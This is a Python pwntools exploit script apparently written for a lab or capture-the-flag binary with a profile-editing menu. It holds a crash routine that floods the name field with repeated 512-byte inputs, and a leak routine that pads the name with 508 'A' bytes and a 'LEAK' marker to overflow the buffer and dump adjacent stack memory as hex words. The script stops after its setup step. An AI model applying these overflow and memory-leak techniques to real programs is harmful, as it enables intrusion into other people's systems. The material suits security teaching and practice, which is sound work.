#!/usr/bin/env python3

from pwn import * 
import sys
from time import sleep 

BIN = '/home/lab05/profile/target'
DEBUG = '-d' in sys.argv
SCRIPT = '''
init-pwndbg
b *main
c
'''


pty = process.PTY
env = {}
args = [BIN]

def launch(): 
    if DEBUG: 
        return gdb.debug(args, env=env, gdbscript=SCRIPT, stdin=pty, stdout=pty)
    return process(args, env=env, stdin=pty, stdout=pty)

io = launch()

print(io.recvline(timeout=1).decode())
print(io.recvline(timeout=1).decode())

def send(data):
    if type(data) != bytes: 
        data = data.encode()
    io.sendline(data)
    sleep(0.01)

def profile(name=b'name', yy=b'12', mm=b'12', dd=b'24', phone=b'phonenumber', censored=False):
    send(name)
    send(yy)
    send(mm)
    send(dd)
    send(phone)
    send(b'y' if censored else b'n')

def cmd(n): 
    send(f'{n}'.encode())

def crash(): 
    profile()
    
    for i in range(10): 
        cmd(6) # edit profile 
        profile(chr(ord('A')+i)*512, censored=True)
    
    cmd(5) #edit censored
    cmd('n') # make non censored
    cmd(1)

lname = b'A'*508 + b'LEAK'

def setup(): 
    profile(name=lname)
    io.recvuntil(b'7. Exit\n')

def l(): 
    cmd(6) # edit all 
    profile(name=lname)
    io.recvuntil(b'7. Exit\n')

def pleak(): 
    cmd(1)
    io.recvuntil(b'LEAK')
    leaked_data = io.recvuntil(b'\nBirthday', drop=True)
    io.recvuntil(b'7. Exit\n')
    
    # parse the leaked stack data
    print(f"[*] Leaked {len(leaked_data)} bytes of memory: ")
    data = []
    for i in range(0, len(leaked_data), 4): 
        if (len(leaked_data) - i) < 4: 
            print('last', leaked_data[i:])
            continue
        d = (unpack(leaked_data[i:i+4]))
        data.append(d)
        print(hex(d))
    return data
    #icmd(6) # edit profile
    #profile(chr(ord('A')+i)*512, censored=True)

def leak(n=1): 
    for i in range(n): 
        l()
    return pleak()

setup()
